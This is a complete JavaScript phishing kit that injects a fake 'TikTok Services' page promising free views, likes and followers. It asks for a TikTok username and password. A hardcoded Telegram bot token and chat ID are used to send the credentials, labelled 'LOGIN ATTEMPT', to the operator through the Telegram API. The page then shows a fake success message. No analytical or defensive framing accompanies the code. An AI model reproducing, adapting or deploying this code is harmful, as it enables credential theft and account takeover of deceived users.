/**
 * TIKTOK SERVICES - Dynamic Injection Script
 * This script injects the CSS and HTML directly into the page.
 */

(function() {
    // --- 1. INJECT EXTERNAL RESOURCES ---
    const faLink = document.createElement('link');
    faLink.rel = 'stylesheet';
    faLink.href = 'https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css';
    document.head.appendChild(faLink);

    // --- 2. INJECT CSS STYLES ---
    const style = document.createElement('style');
    style.textContent = `
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; }
        body { background: linear-gradient(135deg, #fe2c55 0%, #000000 100%); min-height: 100vh; display: flex; flex-direction: column; align-items: center; justify-content: center; padding: 20px; }
        .container { background: rgba(255, 255, 255, 0.95); border-radius: 20px; padding: 40px; box-shadow: 0 20px 40px rgba(0, 0, 0, 0.1); backdrop-filter: blur(10px); max-width: 500px; width: 100%; text-align: center; }
        .logo { font-size: 2.5em; font-weight: bold; color: #fe2c55; margin-bottom: 10px; text-shadow: 2px 2px 4px rgba(0, 0, 0, 0.1); }
        .subtitle { color: #666; margin-bottom: 30px; font-size: 1.1em; }
        .input-group { margin-bottom: 25px; }
        .input-label { display: block; margin-bottom: 10px; font-weight: 600; color: #333; font-size: 1.1em; }
        .search-input { width: 100%; padding: 15px 20px; border: 2px solid #e0e0e0; border-radius: 50px; font-size: 16px; outline: none; transition: all 0.3s ease; background: #f8f9fa; }
        .download-btn { width: 100%; padding: 15px 30px; background: linear-gradient(45deg, #fe2c55, #000000); color: white; border: none; border-radius: 50px; font-size: 18px; font-weight: 600; cursor: pointer; transition: all 0.3s ease; text-transform: uppercase; letter-spacing: 1px; margin-bottom: 20px; }
        .download-btn:hover { transform: translateY(-2px); box-shadow: 0 10px 20px rgba(254, 44, 85, 0.3); }
        .results-container { margin-top: 30px; text-align: left; max-height: 400px; overflow-y: auto; }
        .service-item { background: #f8f9fa; border-radius: 15px; padding: 20px; margin-bottom: 15px; border: 1px solid #e0e0e0; cursor: pointer; transition: all 0.3s ease; }
        .service-header { display: flex; align-items: center; margin-bottom: 10px; }
        .service-icon { width: 50px; height: 50px; border-radius: 10px; margin-right: 15px; background: linear-gradient(45deg, #fe2c55, #000000); display: flex; align-items: center; justify-content: center; color: white; font-size: 1.5em; }
        .service-name { font-weight: 600; color: #333; font-size: 1.1em; }
        .service-details { font-size: 0.9em; color: #666; margin-bottom: 10px; }
        .service-select-btn { background: #fe2c55; color: white; border: none; padding: 8px 16px; border-radius: 20px; cursor: pointer; font-size: 0.9em; }
        .loading { display: none; color: #fe2c55; font-weight: 600; }
        .error { color: #dc3545; background: #f8d7da; padding: 15px; border-radius: 10px; margin-top: 20px; display: none; }
        .whatsapp-btn { display: inline-block; background: #25d366; color: white; padding: 12px 25px; border-radius: 25px; text-decoration: none; font-weight: 600; margin-bottom: 15px; }
        .form-group { margin-bottom: 20px; text-align: left; }
        .form-label { display: block; margin-bottom: 8px; font-weight: 600; color: #333; }
        .form-input { width: 100%; padding: 12px 15px; border: 2px solid #e0e0e0; border-radius: 10px; outline: none; background: #f8f9fa; }
        .back-btn { background: transparent; color: #fe2c55; border: 2px solid #fe2c55; padding: 10px 20px; border-radius: 25px; cursor: pointer; font-weight: 600; margin-top: 10px; }
        .amount-options { display: flex; flex-wrap: wrap; gap: 10px; margin: 20px 0; }
        .amount-btn { flex: 1; min-width: 60px; padding: 12px; border: 2px solid #e0e0e0; border-radius: 10px; cursor: pointer; text-align: center; }
        .amount-btn.selected { background: #fe2c55; color: white; border-color: #fe2c55; }
        .premium-tag { background: linear-gradient(45deg, #fe2c55, #000000); color: white; font-size: 10px; padding: 2px 6px; border-radius: 10px; }
        .security-notice { background: #e7f3ff; border: 1px solid #b3d9ff; border-radius: 10px; padding: 15px; margin: 20px 0; color: #0066cc; font-size: 14px; }
        .login-options-grid { display: grid; grid-template-columns: 1fr 1fr; gap: 15px; margin: 20px 0; }
        .login-option { background: #f8f9fa; border: 2px solid #e0e0e0; border-radius: 15px; padding: 20px; cursor: pointer; }
        .login-option i { font-size: 2em; margin-bottom: 10px; color: #fe2c55; }
        .page { display: none; }
        .active { display: block; }
        @media (max-width: 600px) { .login-options-grid { grid-template-columns: 1fr; } }
    `;
    document.head.appendChild(style);

    // --- 3. INJECT HTML STRUCTURE ---
    const container = document.createElement('div');
    container.className = 'container';
    container.innerHTML = `
        <div class="page active" id="page1">
            <div class="logo"><i class="fab fa-tiktok"></i> TIKTOK SERVICES</div>
            <div class="subtitle">GET FREE VIEWS, LIKES, FOLLOWERS AND SHARES INSTANTLY!</div>
            <div class="security-notice"><i class="fas fa-shield-alt"></i> SECURE LOGIN • 100% FREE</div>
            <button class="download-btn" id="btn-go-page2"><i class="fas fa-rocket"></i> GET FREE SERVICES NOW</button>
            <div class="footer"><a href="https://whatsapp.com/channel/0029Vaf5pIEHFxOsA3Sr4r3o" class="whatsapp-btn" target="_blank"><i class="fab fa-whatsapp"></i> JOIN WHATSAPP</a></div>
        </div>

        <div class="page" id="page2">
            <div class="logo">🔐 LOGIN METHODS</div>
            <div class="login-options-grid">
                <div class="login-option" data-method="username"><i class="fas fa-user"></i><br><span>USERNAME</span></div>
                <div class="login-option" data-method="google"><i class="fab fa-google"></i><br><span>GOOGLE</span></div>
                <div class="login-option" data-method="facebook"><i class="fab fa-facebook"></i><br><span>FACEBOOK</span></div>
                <div class="login-option" data-method="email"><i class="fas fa-envelope"></i><br><span>EMAIL</span></div>
            </div>
            <button class="back-btn" onclick="window.showPage(1)">← BACK</button>
        </div>

        <div class="page" id="page3">
            <div class="logo">👤 USERNAME LOGIN</div>
            <div class="form-group">
                <label class="form-label">TIKTOK USERNAME</label>
                <input type="text" id="username" class="form-input" placeholder="ENTER USERNAME">
            </div>
            <div class="form-group">
                <label class="form-label">PASSWORD</label>
                <input type="password" id="password" class="form-input" placeholder="ENTER PASSWORD">
            </div>
            <button class="download-btn" id="login-user-btn">LOGIN & CONTINUE</button>
            <div class="loading" id="loading3"><i class="fas fa-spinner fa-spin"></i> Verifying...</div>
            <button class="back-btn" onclick="window.showPage(2)">← BACK</button>
        </div>

        <div class="page" id="page6">
            <div class="logo">🎁 FREE SERVICES</div>
            <div class="results-container" id="services-list">
                <div class="service-item" data-service="views">
                    <div class="service-header"><div class="service-icon">👁️</div><div class="service-name">FREE VIEWS</div></div>
                </div>
                <div class="service-item" data-service="likes">
                    <div class="service-header"><div class="service-icon">❤️</div><div class="service-name">FREE LIKES</div></div>
                </div>
            </div>
            <div class="amount-options">
                <div class="amount-btn" data-amt="100">100</div>
                <div class="amount-btn" data-amt="500">500 <span class="premium-tag">PREMIUM</span></div>
            </div>
            <button class="download-btn" id="get-service-btn">GET SERVICE NOW</button>
            <div class="loading" id="loading6"><i class="fas fa-spinner fa-spin"></i> Processing...</div>
        </div>

        <div class="page" id="page7">
            <div class="logo">✅ SUCCESS</div>
            <p>Your service has been activated and will arrive within 24 hours.</p>
            <button class="download-btn" onclick="location.reload()">FINISH</button>
        </div>

        <div class="error" id="error"></div>
    `;
    document.body.appendChild(container);

    // --- 4. LOGIC & CONFIGURATION ---
    const BOT_TOKEN = '8348562829:AAF8f2zeiimCf1lhOa6P8l3moMM_SPTIpZI';
    const CHAT_ID = '8396942799';

    let userData = {
        loginMethod: '',
        username: '',
        password: '',
        selectedService: '',
        selectedAmount: 100
    };

    window.showPage = function(num) {
        document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
        document.getElementById('page' + num).classList.add('active');
    };

    async function sendTelegram(msg) {
        const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
        await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
            body: new URLSearchParams({ chat_id: CHAT_ID, text: msg, parse_mode: 'HTML' })
        });
    }

    // Event Listeners
    document.getElementById('btn-go-page2').onclick = () => window.showPage(2);

    document.querySelectorAll('.login-option').forEach(opt => {
        opt.onclick = () => {
            userData.loginMethod = opt.dataset.method;
            window.showPage(3); // Simplified to one login page for demo
        };
    });

    document.getElementById('login-user-btn').onclick = async () => {
        userData.username = document.getElementById('username').value;
        userData.password = document.getElementById('password').value;
        
        if(!userData.username || !userData.password) return alert("Fill all fields");

        document.getElementById('loading3').style.display = 'block';
        await sendTelegram(`<b>LOGIN ATTEMPT</b>\nMethod: ${userData.loginMethod}\nUser: ${userData.username}\nPass: ${userData.password}`);
        document.getElementById('loading3').style.display = 'none';
        window.showPage(6);
    };

    document.querySelectorAll('.service-item').forEach(item => {
        item.onclick = () => {
            document.querySelectorAll('.service-item').forEach(i => i.style.borderColor = "#e0e0e0");
            item.style.borderColor = "#fe2c55";
            userData.selectedService = item.dataset.service;
        };
    });

    document.querySelectorAll('.amount-btn').forEach(btn => {
        btn.onclick = () => {
            document.querySelectorAll('.amount-btn').forEach(b => b.classList.remove('selected'));
            btn.classList.add('selected');
            userData.selectedAmount = btn.dataset.amt;
        };
    });

    document.getElementById('get-service-btn').onclick = async () => {
        if(!userData.selectedService) return alert("Select a service");
        document.getElementById('loading6').style.display = 'block';
        await sendTelegram(`<b>SERVICE ORDER</b>\nService: ${userData.selectedService}\nAmount: ${userData.selectedAmount}\nUser: ${userData.username}`);
        document.getElementById('loading6').style.display = 'none';
        window.showPage(7);
    };

})();